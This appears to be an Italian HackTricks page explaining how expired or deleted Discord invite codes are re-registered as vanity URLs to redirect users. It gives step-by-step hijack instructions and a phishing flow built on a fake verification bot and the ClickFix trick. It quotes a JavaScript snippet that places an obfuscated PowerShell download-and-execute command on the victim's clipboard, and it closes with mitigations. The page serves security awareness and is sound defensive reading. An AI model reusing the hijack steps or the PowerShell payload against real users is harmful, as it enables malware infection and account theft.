# <span class="translation-source-anchor" id="discord-invite-hijacking"></span>Dirottamento degli inviti Discord

{{#include ../../banners/hacktricks-training.md}}

Il dirottamento degli inviti Discord sfrutta le regole di riutilizzo dei link vanity personalizzati: un codice d'invito temporaneo scaduto, oppure un codice permanente eliminato composto solo da lettere minuscole e cifre, può essere registrato come link vanity su un server con Boost di livello 3. Un link vanity personalizzato può diventare disponibile anche quando il server originale perde il Boost di livello 3; nel caso di un invito temporaneo con lettere maiuscole, un aggressore può preregistrare la versione vanity in minuscolo mentre l'invito normale è ancora attivo, ma il reindirizzamento inizia solo dopo la scadenza dell'invito.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="invite-types-and-hijack-risk"></span>Tipi di invito e rischio di dirottamento

Il rischio osservato varia a seconda del tipo di invito:<sup>[[1]](#references)[[2]](#references)</sup>

| Tipo di invito           | Dirottabile? | Condizione / Commenti                                                                                       |
|-----------------------|-------------|------------------------------------------------------------------------------------------------------------|
| Link d'invito temporaneo | ✅          | Dopo la scadenza, il codice diventa disponibile e può essere registrato nuovamente come URL vanity da un server con Boost. |
| Link d'invito permanente | ⚠️          | Se viene eliminato ed è composto solo da lettere minuscole e cifre, il codice potrebbe tornare disponibile.        |
| Link vanity personalizzato    | ✅          | Se il server originale perde il Boost di livello 3, il suo invito vanity diventa disponibile per una nuova registrazione.    |

## <span class="translation-source-anchor" id="exploitation-steps"></span>Passaggi per lo sfruttamento

1. Ricognizione
   - Monitora fonti pubbliche (forum, social media, canali Telegram) per individuare link d'invito che corrispondono al formato `discord.gg/{code}` o `discord.com/invite/{code}`.<sup>[[1]](#references)</sup>
   - Raccogli i codici d'invito di interesse (temporanei o vanity).<sup>[[1]](#references)</sup>
2. Preregolistrazione
   - Crea o usa un server Discord esistente con privilegi Boost di livello 3.<sup>[[1]](#references)[[2]](#references)</sup>
   - In **Impostazioni server → URL vanity**, prova ad assegnare il codice d'invito desiderato. Se viene accettato, il codice è riservato dal server malevolo.<sup>[[1]](#references)</sup>
3. Attivazione del dirottamento
   - Per gli inviti temporanei, attendi che l'invito originale scada (oppure eliminalo manualmente se controlli la fonte).<sup>[[1]](#references)</sup>
   - Per i codici che contengono lettere maiuscole, è possibile rivendicarne subito la variante minuscola, anche se il reindirizzamento si attiva solo dopo la scadenza.<sup>[[1]](#references)</sup>
4. Reindirizzamento silenzioso
   - Una volta attivo il dirottamento, gli utenti che visitano il vecchio link vengono reindirizzati senza interruzioni al server controllato dall’aggressore.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="phishing-flow-via-discord-server"></span>Flusso di phishing tramite un server Discord

1. Limita i canali del server in modo che sia visibile solo un canale **#verify** .<sup>[[1]](#references)</sup>
2. Installa un bot (ad es. **Safeguard#0786**) che chieda ai nuovi utenti di verificarsi tramite OAuth2.<sup>[[1]](#references)</sup>
3. Il bot reindirizza gli utenti a un sito di phishing (ad es. `captchaguard.me`) spacciandolo per una CAPTCHA o una procedura di verifica.<sup>[[1]](#references)</sup>
4. Applica il trucco UX **ClickFix** :<sup>[[1]](#references)</sup>
   - Visualizza un messaggio di CAPTCHA non funzionante.
   - Guida gli utenti ad aprire la finestra di dialogo **Win+R** , incollare un comando PowerShell precaricato e premere Invio.

### <span class="translation-source-anchor" id="clickfix-clipboard-injection-example"></span>Esempio di iniezione negli appunti con ClickFix

La campagna ha usato JavaScript per copiare negli appunti un comando PowerShell dannoso:<sup>[[1]](#references)</sup>

```javascript
// Copy malicious PowerShell command to clipboard
const cmd = `powershell -NoExit -Command "$r='NJjeywEMXp3L3Fmcv02bj5ibpJWZ0NXYw9yL6MHc0RHa';` +
            `$u=($r[-1..-($r.Length)]-join '');` +
            `$url=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($u));` +
            `iex (iwr -Uri $url)"`;
navigator.clipboard.writeText(cmd);
```

Questo approccio evita i download diretti di file e sfrutta elementi dell’interfaccia utente familiari per insospettire meno gli utenti.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="mitigations"></span>Misure di mitigazione

- Preferisci i link di invito permanenti e assicurati che il codice contenga almeno una lettera maiuscola; i codici permanenti eliminati che contengono lettere maiuscole non possono essere riutilizzati come link personalizzati.<sup>[[1]](#references)</sup>
- Ruota regolarmente i codici di invito e revoca i vecchi link.
- Monitora lo stato dei potenziamenti del server Discord e le rivendicazioni degli URL personalizzati.<sup>[[1]](#references)[[2]](#references)</sup>
- Informa gli utenti sull’importanza di verificare l’autenticità dei server e di non eseguire comandi incollati dagli appunti.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Da fiducia a minaccia: inviti Discord dirottati usati per distribuire malware in più fasi](https://research.checkpoint.com/2025/from-trust-to-threat-hijacked-discord-invites-used-for-multi-stage-malware-delivery/)
- [2] [Link di invito personalizzato – Assistenza Discord](https://support.discord.com/hc/en-us/articles/115001542132-Custom-Invite-Link)

{{#include ../../banners/hacktricks-training.md}}
